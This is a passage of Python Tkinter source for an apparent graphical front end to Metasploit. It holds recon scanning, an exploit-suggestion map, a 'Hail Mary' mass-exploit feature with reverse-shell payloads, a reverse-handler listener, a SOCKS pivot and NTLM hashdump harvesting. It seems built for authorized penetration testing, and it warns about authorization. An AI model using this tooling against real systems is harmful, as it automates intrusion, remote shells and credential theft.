        rank = getattr(mod, "rank", "")
        self.mod_rank.config(text=f"{mtype.upper()}   •   rank: {rank}" if rank else mtype.upper())
        self.mod_desc.config(text=" ".join((mod.description or "").split()))

        # Payload picker only for exploits
        if mtype == "exploit":
            self.payload_row.pack(fill="x", pady=(2, 0))
            try:
                payloads = mod.payloads
            except Exception:
                payloads = []
            self.payload_cb.config(values=payloads)
            self.payload_var.set("")
            self._cur_payload = None
            self._cur_payload_name = ""
        else:
            self.payload_row.pack_forget()
            self.payload_var.set("")
            self._cur_payload = None
            self._cur_payload_name = ""

        self.run_btn.config(state="normal")
        self._refresh_options()

    def _refresh_options(self):
        mod = self._cur_module
        if mod is None:
            return
        self.opt_tree.delete(*self.opt_tree.get_children())
        missing = set(mod.missing_required)
        for opt in mod.options:
            info = mod.optioninfo(opt)
            if info.get("advanced") and not self.adv_var.get():
                continue
            val = mod[opt]
            if val is None:
                val = info.get("default", "")
            required = info.get("required", False)
            is_missing = opt in missing
            req_txt = ("● required" if is_missing else "required") if required else ""
            desc = " ".join((info.get("desc") or "").split())
            tags = ("missing",) if is_missing else ()
            self.opt_tree.insert(
                "", "end", iid=opt,
                values=(opt, "" if val is None else val, req_txt, desc),
                tags=tags,
            )
        if self._cur_payload is not None:
            pl = self._cur_payload
            pl_missing = set(pl.missing_required)
            for opt in pl.options:
                info = pl.optioninfo(opt)
                if info.get("advanced") and not self.adv_var.get():
                    continue
                val = pl[opt]
                if val is None:
                    val = info.get("default", "")
                required = info.get("required", False)
                is_missing = opt in pl_missing
                req_txt = ("● required" if is_missing else "required") if required else ""
                desc = " ".join((info.get("desc") or "").split())
                tags = ("payload", "missing") if is_missing else ("payload",)
                self.opt_tree.insert(
                    "", "end", iid=payload_iid(opt),
                    values=(opt, "" if val is None else val, req_txt, desc),
                    tags=tags,
                )
        self._update_missing_label()
        self._update_preview()

    def _on_payload_select(self, event=None):
        """Load the picked payload module so its options can be shown/edited.
        Idempotent: reselecting the same name keeps whatever was already edited."""
        name = self.payload_var.get().strip()
        if name == self._cur_payload_name and self._cur_payload is not None:
            return self._cur_payload
        try:
            self._cur_payload = self.client.modules.use("payload", name) if name else None
        except Exception:
            self._cur_payload = None
        self._cur_payload_name = name
        self._refresh_options()
        return self._cur_payload

    def _update_missing_label(self):
        missing = self._cur_module.missing_required if self._cur_module else []
        if missing:
            self.missing_lbl.config(text="Missing required:  " + ", ".join(missing))
        else:
            self.missing_lbl.config(text="")

    def _update_preview(self):
        mod = self._cur_module
        if mod is None:
            return
        lines = build_commands(
            self.mod_type.get(), mod.fullname, dict(mod.runoptions), self.payload_var.get().strip()
        )
        self.cmd_preview.config(state="normal")
        self.cmd_preview.delete("1.0", "end")
        self.cmd_preview.insert("1.0", "\n".join(lines))
        self.cmd_preview.config(state="disabled")

    def _edit_option(self, event):
        if self.opt_tree.identify_row(event.y) == "":
            return
        item = self.opt_tree.identify_row(event.y)
        col = self.opt_tree.identify_column(event.x)
        if col != "#2" or self._cur_module is None:  # only the Setting column
            return
        is_pl, opt = parse_opt_iid(item)
        target = self._cur_payload if is_pl else self._cur_module
        if target is None:
            return
        x, y, w, h = self.opt_tree.bbox(item, "#2")
        cur = target[opt]
        var = tk.StringVar(value="" if cur is None else str(cur))
        entry = ttk.Entry(self.opt_tree, textvariable=var)
        entry.place(x=x, y=y, width=w, height=h)
        entry.focus()
        entry.select_range(0, "end")

        def commit(event=None):
            val = var.get().strip()
            try:
                if val == "":
                    target.runoptions.pop(opt, None)
                else:
                    target[opt] = val
            except Exception as e:
                messagebox.showerror("Invalid value", str(e))
            entry.destroy()
            self._refresh_options()

        entry.bind("<Return>", commit)
        entry.bind("<Escape>", lambda e: entry.destroy())
        entry.bind("<FocusOut>", commit)

    def _run_module(self):
        mod = self._cur_module
        if mod is None:
            return
        missing = mod.missing_required
        if missing:
            if not messagebox.askyesno(
                "Required options missing",
                "These required options are not set:\n\n"
                + ", ".join(missing)
                + "\n\nRun anyway?",
            ):
                return
        mtype = self.mod_type.get()
        try:
            if mtype == "exploit" and self.payload_var.get().strip():
                payload = self._on_payload_select()
                result = mod.execute(payload=payload)
            else:
                result = mod.execute()
        except Exception as e:
            messagebox.showerror(
                "Run failed",
                f"{e}\n\nFallback: use the Console tab and paste the COMMANDS block.",
            )
            return
        jid = result.get("job_id") if isinstance(result, dict) else result
        messagebox.showinfo("Started", f"Module launched.\nJob: {jid}")
        self._refresh_jobs()
        self.nb.select(self.jobs_tab)  # jump to Jobs

    # ---------- Recon tab (fingerprint target -> suggest exploits) ----------
    def _build_recon_tab(self):
        tab = ttk.Frame(self.nb, padding=10)
        self.nb.add(tab, text="  Recon  ")
        self.recon_tab = tab

        top = ttk.Frame(tab)
        top.pack(fill="x", pady=(0, 8))
        ttk.Label(top, text="Target").pack(side="left")
        self.recon_target = tk.StringVar()
        ttk.Entry(top, textvariable=self.recon_target, width=20).pack(side="left", padx=(6, 12))
        ttk.Label(top, text="Ports").pack(side="left")
        self.recon_ports = tk.StringVar(value="1-1000")
        ttk.Entry(top, textvariable=self.recon_ports, width=12).pack(side="left", padx=(6, 12))
        ttk.Label(top, text="Backend").pack(side="left")
        self.recon_backend = tk.StringVar(value="MSF scanners")
        self.recon_backend_cb = ttk.Combobox(
            top, textvariable=self.recon_backend, width=22, state="readonly",
            values=["MSF scanners", "nmap -sV", "msfdb + nmap (needs DB)"],
        )
        self.recon_backend_cb.pack(side="left", padx=(6, 12))
        self.recon_btn = ttk.Button(top, text="Scan", style="Accent.TButton", command=self._start_scan)
        self.recon_btn.pack(side="left")

        self.recon_tree = ttk.Treeview(tab, columns=("detail", "rank"), show="tree headings")
        self.recon_tree.heading("#0", text="Host / Port / Suggested module")
        self.recon_tree.heading("detail", text="Service / Title")
        self.recon_tree.heading("rank", text="Rank")
        self.recon_tree.column("#0", width=380)
        self.recon_tree.column("detail", width=340)
        self.recon_tree.column("rank", width=90)
        self.recon_tree.pack(fill="both", expand=True)
        self.recon_tree.bind("<Double-1>", self._recon_use_selected)

        btns = ttk.Frame(tab)
        btns.pack(fill="x", pady=(8, 0))
        ttk.Button(btns, text="Use module", command=self._recon_use_selected).pack(side="left")
        ttk.Button(btns, text="Check vuln", command=self._recon_check_selected).pack(side="left", padx=8)
        self.recon_status = ttk.Label(
            tab, text="⚠  Scan only targets you are authorized to test.",
            style="Muted.TLabel",
        )
        self.recon_status.pack(anchor="w", pady=(6, 0))

        self.recon_q = queue.Queue()
        self._recon_suggest = {}   # tree iid -> (module_type, module_name)
        self._recon_host_iid = None

    def _start_scan(self):
        backend = self.recon_backend.get()
        if backend.startswith("msfdb") and not self.has_db:
            messagebox.showinfo(
                "Database not connected",
                "The msfdb backend needs msfrpcd connected to a database. Run "
                "'msfdb init' in WSL and restart msfrpcd, then reconnect.\n\n"
                "Use 'MSF scanners' or 'nmap -sV' meanwhile.",
            )
            return
        target = self.recon_target.get().strip()
        if not target:
            messagebox.showerror("Missing target", "Enter a target host/IP (authorized only).")
            return
        ports = self.recon_ports.get().strip() or "1-1000"
        self.recon_tree.delete(*self.recon_tree.get_children())
        self._recon_suggest.clear()
        self.recon_btn.config(state="disabled")
        self.recon_status.config(text=f"Scanning {target} ports {ports} ({backend}) …")
        if backend.startswith("msfdb"):
            worker = self._scan_worker_msfdb
        elif backend.startswith("nmap"):
            worker = self._scan_worker_nmap
        else:
            worker = self._scan_worker
        threading.Thread(target=worker, args=(target, ports), daemon=True).start()
        self.after(300, self._poll_recon)

    def _scan_worker(self, target, ports):
        cid = None
        try:
            con = self.client.consoles.console()
            cid = con.cid
            con.write("use auxiliary/scanner/portscan/tcp\n")
            con.write(f"set RHOSTS {target}\nset PORTS {ports}\nset THREADS 50\nrun\n")
            text = ""
            idle = 0
            for _ in range(1200):  # ~10 min hard cap
                r = self.client.consoles.console(cid).read()
                text += r.get("data", "")
                if not r.get("busy"):
                    idle += 1
                    if idle >= 4:
                        break
                else:
                    idle = 0
                time.sleep(0.5)
            by_host = parse_open_ports_by_host(text)
            if not by_host:
                self.recon_q.put(("done", target, 0))
                return
            total = 0
            for ip, open_ports in by_host.items():
                services = [{"port": p, "service": PORT_SERVICE.get(p, ""), "product": ""}
                            for p in open_ports]
                rows = []
                for s in services:
                    rows.append((s["port"], s["service"] or "unknown",
                                 self._suggest_for_terms({s["service"]})))
                total += len(services)
                self.recon_q.put(("rhost", ip, services, rows))
            self.recon_q.put(("done", target, total))
        except Exception as e:
            self.recon_q.put(("error", str(e)))
        finally:
            if cid is not None:
                try:
                    self.client.consoles.destroy(cid)
                except Exception:
                    pass

    def _scan_worker_nmap(self, target, ports):
        try:
            cmd = NMAP_CMD + ["-sV", "-oX", "-", "-p", ports, target]
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=1200)
            hosts = parse_nmap_hosts(proc.stdout)
            if not hosts and proc.returncode != 0:
                self.recon_q.put(("error", (proc.stderr or "nmap failed").strip()[:400]))
                return
            total = 0
            for h in hosts:
                ip, services = h["ip"], h["services"]
                total += len(services)
                rows = []
                for s in services:
                    label = s["service"] or "unknown"
                    if s["product"]:
                        label = f"{label}  •  {s['product']} {s['version']}".rstrip()
                    pterms = product_terms(s["product"])
                    terms = pterms if pterms else {s["service"], PORT_SERVICE.get(s["port"], "")}
                    rows.append((s["port"], label, self._suggest_for_terms(terms)))
                self.recon_q.put(("rhost", ip, services, rows))
            self.recon_q.put(("done", target, total))
        except subprocess.TimeoutExpired:
            self.recon_q.put(("error", "nmap timed out"))
        except FileNotFoundError:
            self.recon_q.put(("error", "Could not run wsl/nmap. Is the WSL 'Ubuntu' distro available?"))
        except Exception as e:
            self.recon_q.put(("error", str(e)))

    def _scan_worker_msfdb(self, target, ports):
        """msfdb backend (B8): db_nmap imports into the DB, then read hosts,
        services and vulns back. OS from host os_name; vulns mark the map."""
        cid = None
        try:
            con = self.client.consoles.console()
            cid = con.cid
            self.client.consoles.console(cid).write(f"db_nmap -sV -p {ports} {target}\n")
            idle = 0
            for _ in range(1800):
                r = self.client.consoles.console(cid).read()
                if not r.get("busy"):
                    idle += 1
                    if idle >= 4:
                        break
                else:
                    idle = 0
                time.sleep(0.5)
            ws = self.client.db.workspaces.workspace("default")
            hosts = {h.get("address"): h for h in ws.hosts.list}
            svc_by_host = {}
            for s in ws.services.list:
                if s.get("state") != "open":
                    continue
                ip = s.get("host")
                svc_by_host.setdefault(ip, []).append({
                    "port": s.get("port"),
                    "service": (s.get("name") or "").split("/")[-1],
                    "product": s.get("info") or "",
                })
            vuln_hosts = set()
            try:
                for v in ws.vulns.list:
                    if v.get("host"):
                        vuln_hosts.add(v.get("host"))
            except Exception:
                pass
            total = 0
            for ip, services in svc_by_host.items():
                total += len(services)
                rows = []
                for s in services:
                    label = s["service"] or "unknown"
                    if s["product"]:
                        label = f"{label}  •  {s['product']}"
                    pterms = product_terms(s["product"])
                    terms = pterms if pterms else {s["service"], PORT_SERVICE.get(s["port"], "")}
                    rows.append((s["port"], label, self._suggest_for_terms(terms)))
                os_override = os_from_name((hosts.get(ip) or {}).get("os_name"))
                self.recon_q.put(("rhost", ip, services, rows, os_override, ip in vuln_hosts))
            self.recon_q.put(("done", target, total))
        except Exception as e:
            self.recon_q.put(("error", str(e)))
        finally:
            if cid is not None:
                try:
                    self.client.consoles.destroy(cid)
                except Exception:
                    pass

    def _suggest_for_terms(self, terms):
        """Search MSF for exploit modules matching any of the service terms,
        deduped and sorted best-rank-first. Shared by both recon backends."""
        pool = {}
        for term in [t for t in terms if t]:
            try:
                for item in self.client.modules.search(term):
                    if item.get("type") != "exploit":
                        continue
                    full = item.get("fullname", "")
                    if full:
                        pool.setdefault(full, item.get("rank", ""))
            except Exception:
                pass
        ranked = sorted(pool.items(), key=lambda kv: RANK_ORDER.get(kv[1], 0), reverse=True)
        return ranked[:15]

    def _poll_recon(self):
        try:
            while True:
                msg = self.recon_q.get_nowait()
                kind = msg[0]
                if kind == "rhost":
                    _, ip, services, rows = msg[0:4]
                    os_override = msg[4] if len(msg) > 4 else None
                    vuln = msg[5] if len(msg) > 5 else False
                    host_iid = self.recon_tree.insert(
                        "", "end", text=ip, values=(f"{len(rows)} open ports", ""), open=True,
                    )
                    agg = {}
                    for port, label, suggestions in rows:
                        pid = self.recon_tree.insert(
                            host_iid, "end", text=f"{port}/tcp", values=(label, ""), open=True,
                        )
                        for full, rank in suggestions:
                            if "/" not in full:
                                continue
                            t, name = full.split("/", 1)
                            iid = self.recon_tree.insert(pid, "end", text=full, values=("", rank))
                            self._recon_suggest[iid] = (t, name)
                            agg.setdefault(full, (t, name, rank))
                    host_sugg = sorted(
                        [(t, name, full, rank) for full, (t, name, rank) in agg.items()],
                        key=lambda x: RANK_ORDER.get(x[3], 0), reverse=True,
                    )[:15]
                    self._register_host(ip, services, host_sugg)
                    if os_override:
                        self._hosts[ip]["os"] = os_override
                    if vuln:
                        self._hosts[ip]["vuln"] = True
                    if os_override or vuln:
                        self._draw_targets()
                elif kind == "done":
                    _, target, n = msg
                    self.recon_btn.config(state="normal")
                    self.recon_status.config(
                        text=f"Done: {n} open ports on {target}. Double-click a suggestion to load it."
                    )
                    return
                elif kind == "check":
                    _, name, result = msg
                    self.recon_status.config(text=f"check {name}: {result}")
                    messagebox.showinfo("Check result", f"{name}\n\n{result}")
                elif kind == "error":
                    self.recon_btn.config(state="normal")
                    self.recon_status.config(text="Scan failed.")
                    messagebox.showerror("Scan failed", msg[1])
                    return
        except queue.Empty:
            pass
        self.after(300, self._poll_recon)

    def _recon_use_selected(self, event=None):
        iid = self.recon_tree.focus()
        if iid not in self._recon_suggest:
            return
        mtype, name = self._recon_suggest[iid]
        self.mod_type.set(mtype)
        self._results = None
        self._load_module(mtype, name)
        self.nb.select(self.modules_tab)

    def _recon_check_selected(self):
        iid = self.recon_tree.focus()
        if iid not in self._recon_suggest:
            messagebox.showinfo("Pick a suggestion", "Select a suggested module first.")
            return
        mtype, name = self._recon_suggest[iid]
        target = self.recon_target.get().strip()

        def work():
            try:
                mod = self.client.modules.use(mtype, name)
                for opt in ("RHOSTS", "RHOST"):
                    try:
                        mod[opt] = target
                        break
                    except Exception:
                        continue
                res = mod.check()
                self.recon_q.put(("check", name, str(res)))
            except Exception as e:
                self.recon_q.put(("check", name, f"not supported / error: {e}"))

        self.recon_status.config(text=f"Checking {name} against {target} …")
        threading.Thread(target=work, daemon=True).start()
        self.after(300, self._poll_recon)

    # ---------- Targets tab (Armitage-style host map) ----------
    def _build_targets_tab(self):
        tab = ttk.Frame(self.nb, padding=0)
        self.nb.add(tab, text="  Targets  ")
        self._map_q = queue.Queue()
        self._map_poll_on = False
        self._loot = []
        self._loot_keys = set()

        bar = ttk.Frame(tab, padding=(8, 6))
        bar.pack(fill="x")
        ttk.Label(bar, text="Targets", font=("Segoe UI", 11, "bold")).pack(side="left")
        ttk.Button(bar, text="Save", command=self._save_workspace).pack(side="right")
        ttk.Button(bar, text="Load", command=self._load_workspace).pack(side="right", padx=6)
        ttk.Label(bar, text="right-click a host: attack / check / Hail Mary",
                  style="Muted.TLabel").pack(side="right", padx=12)

        self.tcanvas = tk.Canvas(tab, bg="#141414", highlightthickness=0)
        self.tcanvas.pack(fill="both", expand=True)
        self.tcanvas.bind("<Configure>", lambda e: self._draw_targets())
        legend = ttk.Label(
            tab,
            text="\U0001F427 Linux   ▣ Windows   ? unknown   •   "
                 "red = owned (session)   •   scan in Recon to populate   •   double-click → Recon",
            style="Muted.TLabel",
        )
        legend.place(relx=0.5, rely=1.0, anchor="s", y=-6)

    def _register_host(self, ip, services, suggestions=None):
        new = ip not in self._hosts
        h = self._hosts.setdefault(
            ip, {"services": [], "os": "unknown", "owned": False, "vuln": False, "suggestions": []}
        )
        h["services"] = services
        h["os"] = guess_os(services)
        if suggestions is not None:
            h["suggestions"] = suggestions
        self._draw_targets()
        if new:
            self._animate_appear(ip)

    def _draw_targets(self):
        c = self.tcanvas
        c.delete("all")
        if not self._hosts:
            c.create_text(
                c.winfo_width() // 2 or 300, 120, fill=MUTED,
                text="No targets yet — run a scan in the Recon tab.",
                font=("Segoe UI", 12),
            )
            return
        w = max(c.winfo_width(), 700)
        cols = max(1, (w - 60) // 150)
        self._host_pos = {}
        for idx, ip in enumerate(self._hosts):
            r, col = divmod(idx, cols)
            cx, cy = 90 + col * 150, 90 + r * 160
            self._host_pos[ip] = (cx, cy)
            self._draw_host(ip, cx, cy)

    def _draw_host(self, ip, cx, cy):
        c = self.tcanvas
        info = self._hosts[ip]
        owned, sel, vuln = info["owned"], (ip == self._sel_host), info.get("vuln")
        if owned:
            border = DANGER
        elif vuln:
            border = "#33d17a"
        elif sel:
            border = ACCENT
        else:
            border = "#3a3a3a"
        emphasize = owned or vuln or sel
        tag = f"host:{ip}"
        R = 46
        c.create_rectangle(cx - R, cy - R, cx + R, cy + R, fill="#242424",
                           outline=border, width=3 if emphasize else 1, tags=(tag, "card"))
        osk = info["os"]
        drawer = draw_windows if osk == "windows" else draw_linux if osk == "linux" else draw_unknown
        drawer(c, cx, cy - 8, 46, tag)
        c.create_text(cx, cy + R - 13, text=ip, fill="#e6e6e6",
                      font=("Segoe UI", 9, "bold"), tags=(tag,))
        n = len(info["services"])
        c.create_text(cx, cy + R - 1, text=(f"⚡ owned • {n} svc" if owned else f"{n} svc"),
                      fill=(DANGER if owned else MUTED), font=("Segoe UI", 8), tags=(tag,))
        c.tag_bind(tag, "<Button-1>", lambda e, i=ip: self._select_host(i))
        c.tag_bind(tag, "<Double-1>", lambda e, i=ip: self._host_to_recon(i))
        c.tag_bind(tag, "<Button-3>", lambda e, i=ip: self._host_menu(e, i))

    def _select_host(self, ip):
        self._sel_host = ip
        self._draw_targets()

    def _host_to_recon(self, ip):
        self.recon_target.set(ip)
        self.nb.select(self.recon_tab)

    def _animate_appear(self, ip, frame=0):
        if ip not in self._host_pos:
            return
        tag, (cx, cy) = f"host:{ip}", self._host_pos[ip]
        if frame == 0:
            self.tcanvas.scale(tag, cx, cy, 0.5, 0.5)
        if frame < 8:
            self.tcanvas.scale(tag, cx, cy, 1.09, 1.09)
            self.after(25, lambda: self._animate_appear(ip, frame + 1))

    def _animate_attack(self, ip, frame=0, _prev=None):
        if _prev is not None:
            self.tcanvas.delete(_prev)
        if ip not in self._host_pos or frame >= 12:
            return
        cx, cy = self._host_pos[ip]
        rad = 22 + frame * 9
        col = ("#ff3b3b", "#ff5c5c", "#ff9090")[min(frame // 4, 2)]
        rid = self.tcanvas.create_oval(cx - rad, cy - rad, cx + rad, cy + rad,
                                       outline=col, width=max(1, 3 - frame // 4), tags=("atk",))
        self.after(45, lambda: self._animate_attack(ip, frame + 1, rid))

    # ---- map actions (A1 attack, A2 check, A3 hail mary) ----
    def _host_menu(self, event, ip):
        h = self._hosts.get(ip)
        if not h:
            return
        self._sel_host = ip
        self._draw_targets()
        m = tk.Menu(self, tearoff=0)
        sugg = h.get("suggestions") or []
        if not sugg:
            m.add_command(label="(no suggestions — scan this host first)", state="disabled")
        else:
            for mtype, name, full, rank in sugg[:12]:
                m.add_command(label=f"{full}  [{rank}]",
                              command=lambda t=mtype, n=name, i=ip: self._attack_from_map(t, n, i))
        m.add_separator()
        m.add_command(label="Check all suggestions", command=lambda i=ip: self._check_all(i))
        m.add_command(label="⚡ Hail Mary (fire all)", command=lambda i=ip: self._hail_mary(i))
        m.tk_popup(event.x_root, event.y_root)

    def _attack_from_map(self, mtype, name, ip):
        self.mod_type.set(mtype)
        self._results = None
        self._load_module(mtype, name)
        if self._cur_module is not None:
            for opt in ("RHOSTS", "RHOST"):
                try:
                    self._cur_module[opt] = ip
                    break
                except Exception:
                    continue
            self._refresh_options()
        self.nb.select(self.modules_tab)

    def _check_all(self, ip):
        h = self._hosts.get(ip)
        sugg = (h or {}).get("suggestions") or []
        if not sugg:
            messagebox.showinfo("No suggestions", "Scan this host in Recon first.")
            return

        def work():
            lines, vuln = [], False
            for mtype, name, full, rank in sugg[:12]:
                try:
                    mod = self.client.modules.use(mtype, name)
                    for opt in ("RHOSTS", "RHOST"):
                        try:
                            mod[opt] = ip
                            break
                        except Exception:
                            continue
                    res = str(mod.check())
                    lines.append(f"{full}: {res}")
                    low = res.lower()
                    if "vulnerable" in low and "not vulnerable" not in low:
                        vuln = True
                except Exception as e:
                    lines.append(f"{full}: n/a ({e})")
            self._map_q.put(("checkall", ip, vuln, "\n".join(lines)))

        threading.Thread(target=work, daemon=True).start()
        self._ensure_map_poll()

    def _hail_mary(self, ip):
        h = self._hosts.get(ip)
        sugg = [s for s in ((h or {}).get("suggestions") or []) if s[0] == "exploit"][:12]
        if not sugg:
            messagebox.showinfo("No exploit suggestions", "Scan this host in Recon first.")
            return
        if not messagebox.askyesno(
            "Hail Mary — noisy & intrusive",
            f"Launch {len(sugg)} exploits against {ip} with a default payload, as "
            "background jobs?\n\nThis is very noisy and may crash services. Only on "
            "targets you are authorized to test.",
        ):
            return

        def work():
            launched = 0
            for mtype, name, full, rank in sugg:
                try:
                    mod = self.client.modules.use("exploit", name)
                    for opt in ("RHOSTS", "RHOST"):
                        try:
                            mod[opt] = ip
                            break
                        except Exception:
                            continue
                    payload = self.client.modules.use("payload", "generic/shell_reverse_tcp")
                    try:
                        payload["LHOST"] = local_ip()
                        payload["LPORT"] = 4444
                    except Exception:
                        pass
                    mod.execute(payload=payload)
                    launched += 1
                except Exception:
                    pass
            self._map_q.put(("hail", ip, launched))

        threading.Thread(target=work, daemon=True).start()
        self._animate_attack(ip)
        self._ensure_map_poll()

    def _ensure_map_poll(self):
        if not self._map_poll_on:
            self._map_poll_on = True
            self._poll_map()

    def _poll_map(self):
        try:
            while True:
                msg = self._map_q.get_nowait()
                kind = msg[0]
                if kind == "checkall":
                    _, ip, vuln, report = msg
                    if vuln and ip in self._hosts:
                        self._hosts[ip]["vuln"] = True
                        self._draw_targets()
                    messagebox.showinfo(
                        f"Check results — {ip}",
                        report + ("\n\nAt least one looks VULNERABLE." if vuln else ""),
                    )
                elif kind == "hail":
                    _, ip, launched = msg
                    messagebox.showinfo("Hail Mary",
                                        f"Launched {launched} exploits against {ip}.\n"
                                        "Watch the Sessions and Jobs tabs.")
        except queue.Empty:
            pass
        self.after(300, self._poll_map)

    def _save_workspace(self):
        path = filedialog.asksaveasfilename(
            title="Save targets workspace", defaultextension=".json",
            initialfile="targets.json", filetypes=[("JSON", "*.json")],
        )
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as f:
                json.dump(self._hosts, f, indent=2)
        except OSError as e:
            messagebox.showerror("Save failed", str(e))

    def _load_workspace(self):
        path = filedialog.askopenfilename(
            title="Load targets workspace", filetypes=[("JSON", "*.json")],
        )
        if not path:
            return
        try:
            with open(path, encoding="utf-8") as f:
                data = json.load(f)
            if not isinstance(data, dict):
                raise ValueError("not a targets workspace")
        except (OSError, ValueError, json.JSONDecodeError) as e:
            messagebox.showerror("Load failed", str(e))
            return
        self._hosts = data
        self._sel_host = None
        self._draw_targets()

    def _start_socks(self):
        try:
            m = self.client.modules.use("auxiliary", "server/socks_proxy")
            try:
                m["SRVPORT"] = 1080
                m["VERSION"] = "5"
            except Exception:
                pass
            m.execute()
            messagebox.showinfo("SOCKS proxy", "socks_proxy started on port 1080 (see Jobs).")
        except Exception as e:
            messagebox.showerror("SOCKS failed", str(e))
        self._refresh_jobs()

    def _prompt_cmd(self, runner, prefix, title):
        val = simpledialog.askstring(title, title, parent=self)
        if val:
            runner(f"{prefix} {val}".strip())

    def _harvest_loot(self, out_widget):
        creds = parse_hashdump(out_widget.get("1.0", "end"))
        added = 0
        for c in creds:
            key = (c["user"], c["ntlm"])
            if key not in self._loot_keys:
                self._loot_keys.add(key)
                self._loot.append(c)
                self.loot_tree.insert("", "end", values=(c["user"], c["rid"], c["ntlm"]))
                added += 1
        messagebox.showinfo("Loot", f"Harvested {added} new credential(s).")
        if added:
            self.nb.select(self.loot_tab)

    # ---------- Console tab ----------
    def _build_console_tab(self):
        tab = ttk.Frame(self.nb, padding=10)
        self.nb.add(tab, text="  Console  ")
        self.console_out = scrolledtext.ScrolledText(
            tab, state="disabled", bg="#0c0c0c", fg="#d4d4d4",
            insertbackground="#d4d4d4", font=self.f_mono, borderwidth=0,
            highlightthickness=0, padx=10, pady=8,
        )
        self.console_out.pack(fill="both", expand=True)
        row = ttk.Frame(tab)
        row.pack(fill="x", pady=(8, 0))
        ttk.Label(row, text="msf6 >", font=self.f_mono).pack(side="left", padx=(0, 6))
        self.console_entry = ttk.Entry(row, font=self.f_mono)
        self.console_entry.pack(side="left", fill="x", expand=True)
        self.console_entry.bind("<Return>", self._send_console_cmd)
        ttk.Button(row, text="Send", command=self._send_console_cmd).pack(side="left", padx=(8, 0))
        self.console_status = ttk.Label(tab, text="", style="Muted.TLabel")
        self.console_status.pack(anchor="w", pady=(4, 0))

        c = self.client.consoles.console()
        self.console_id = c.cid
        self._reader_fails = 0
        threading.Thread(target=self._console_reader, daemon=True).start()

    def _console_reader(self):
        """Poll the console for output. A transient RPC hiccup (timeout, brief
        connection blip) must not silently and permanently kill this thread --
        that would make the Console tab go quiet for the rest of the session
        with no indication why. Retry with a short backoff and only give up
        (visibly, via a queued ("err", ...) sentinel) after repeated failures."""
        fails = 0
        while True:
            try:
                data = self.client.consoles.console(self.console_id).read()
                text = data.get("data", "")
                if text:
                    self.console_q.put(text)
                fails = 0
            except Exception as e:
                fails += 1
                keep_going, nap = reader_backoff(fails)
                if not keep_going:
                    self.console_q.put(
                        ("err", f"[console reader stopped after {fails} consecutive errors: {e}]")
                    )
                    return
                self.console_q.put(("err", f"[console read error, retrying: {e}]"))
                time.sleep(nap)
                continue
            time.sleep(0.4)

    def _poll_console(self):
        while not self.console_q.empty():
            item = self.console_q.get_nowait()
            if isinstance(item, tuple):
                kind, message = item
                text = message + "\n"
                self.console_status.config(text=message)
            else:
                text = item
            self.console_out.configure(state="normal")
            self.console_out.insert("end", text)
            self.console_out.see("end")
            self.console_out.configure(state="disabled")
        self.after(200, self._poll_console)

    def _send_console_cmd(self, event=None):
        cmd = self.console_entry.get()
        if not cmd:
            return
        self.console_out.configure(state="normal")
        self.console_out.insert("end", f"\n\033msf6 > {cmd}\n")
        self.console_out.configure(state="disabled")
        self.console_entry.delete(0, "end")
        self.client.consoles.console(self.console_id).write(cmd + "\n")

    # ---------- Listener tab ----------
    def _build_listener_tab(self):
        tab = ttk.Frame(self.nb, padding=24)
        self.nb.add(tab, text="  Listener  ")
        ttk.Label(
            tab, text="Start a reverse handler", font=("Segoe UI", 14, "bold")
        ).grid(row=0, column=0, columnspan=2, sticky="w")
        ttk.Label(
            tab, text="Sets up exploit/multi/handler as a background job so payloads can call back.",
            style="Muted.TLabel",
        ).grid(row=1, column=0, columnspan=2, sticky="w", pady=(2, 18))

        ttk.Label(tab, text="Payload").grid(row=2, column=0, sticky="e", padx=(0, 12), pady=6)
        self.lsn_payload = tk.StringVar(value=COMMON_PAYLOADS[0])
        ttk.Combobox(
            tab, textvariable=self.lsn_payload, values=COMMON_PAYLOADS, width=44
        ).grid(row=2, column=1, sticky="w", pady=6)

        ttk.Label(tab, text="LHOST").grid(row=3, column=0, sticky="e", padx=(0, 12), pady=6)
        self.lsn_lhost = tk.StringVar(value=local_ip())
        ttk.Combobox(
            tab, textvariable=self.lsn_lhost, values=local_ips(), width=44
        ).grid(row=3, column=1, sticky="w", pady=6)
        ttk.Label(
            tab, text="the address the target connects back to",
            style="Muted.TLabel",
        ).grid(row=4, column=1, sticky="w")

        ttk.Label(tab, text="LPORT").grid(row=5, column=0, sticky="e", padx=(0, 12), pady=6)
        self.lsn_lport = tk.StringVar(value="4444")
        ttk.Entry(tab, textvariable=self.lsn_lport, width=46).grid(row=5, column=1, sticky="w", pady=6)

        ttk.Button(
            tab, text="▶  Start listener", style="Accent.TButton",
            command=self._start_listener,
        ).grid(row=6, column=1, sticky="w", pady=(18, 6), ipady=3, ipadx=8)
        self.lsn_status = ttk.Label(tab, text="", style="Muted.TLabel")
        self.lsn_status.grid(row=7, column=0, columnspan=2, sticky="w", pady=(6, 0))

    def _start_listener(self):
        try:
            port = parse_port(self.lsn_lport.get())
        except ValueError as e:
            messagebox.showerror("Invalid LPORT", str(e))
            return
        lhost = self.lsn_lhost.get().strip()
        if not lhost:
            messagebox.showerror("Missing LHOST", "Set LHOST (the callback address).")
            return
        try:
            handler = self.client.modules.use("exploit", "multi/handler")
            payload = self.client.modules.use("payload", self.lsn_payload.get().strip())
            payload["LHOST"] = lhost
            payload["LPORT"] = port
            result = handler.execute(payload=payload)
        except Exception as e:
            messagebox.showerror("Listener failed", str(e))
            return
        jid = result.get("job_id") if isinstance(result, dict) else result
        self.lsn_status.config(
            text=f"Listener running as job {jid}  •  {self.lsn_payload.get()}  @  {lhost}:{port}"
        )
        self._refresh_jobs()
        self.nb.select(self.jobs_tab)

    # ---------- Payload generator tab ----------
    def _build_payloadgen_tab(self):
        tab = ttk.Frame(self.nb, padding=24)
        self.nb.add(tab, text="  Payload  ")
        ttk.Label(
            tab, text="Generate a payload", font=("Segoe UI", 14, "bold")
        ).grid(row=0, column=0, columnspan=2, sticky="w")
        ttk.Label(
            tab, text="msfvenom-style: builds a payload that calls back to your listener.",
            style="Muted.TLabel",
        ).grid(row=1, column=0, columnspan=2, sticky="w", pady=(2, 18))

        ttk.Label(tab, text="Payload").grid(row=2, column=0, sticky="e", padx=(0, 12), pady=6)
        self.gen_payload = tk.StringVar(value=COMMON_PAYLOADS[0])
        ttk.Combobox(
            tab, textvariable=self.gen_payload, values=COMMON_PAYLOADS, width=44
        ).grid(row=2, column=1, sticky="w", pady=6)

        ttk.Label(tab, text="Format").grid(row=3, column=0, sticky="e", padx=(0, 12), pady=6)
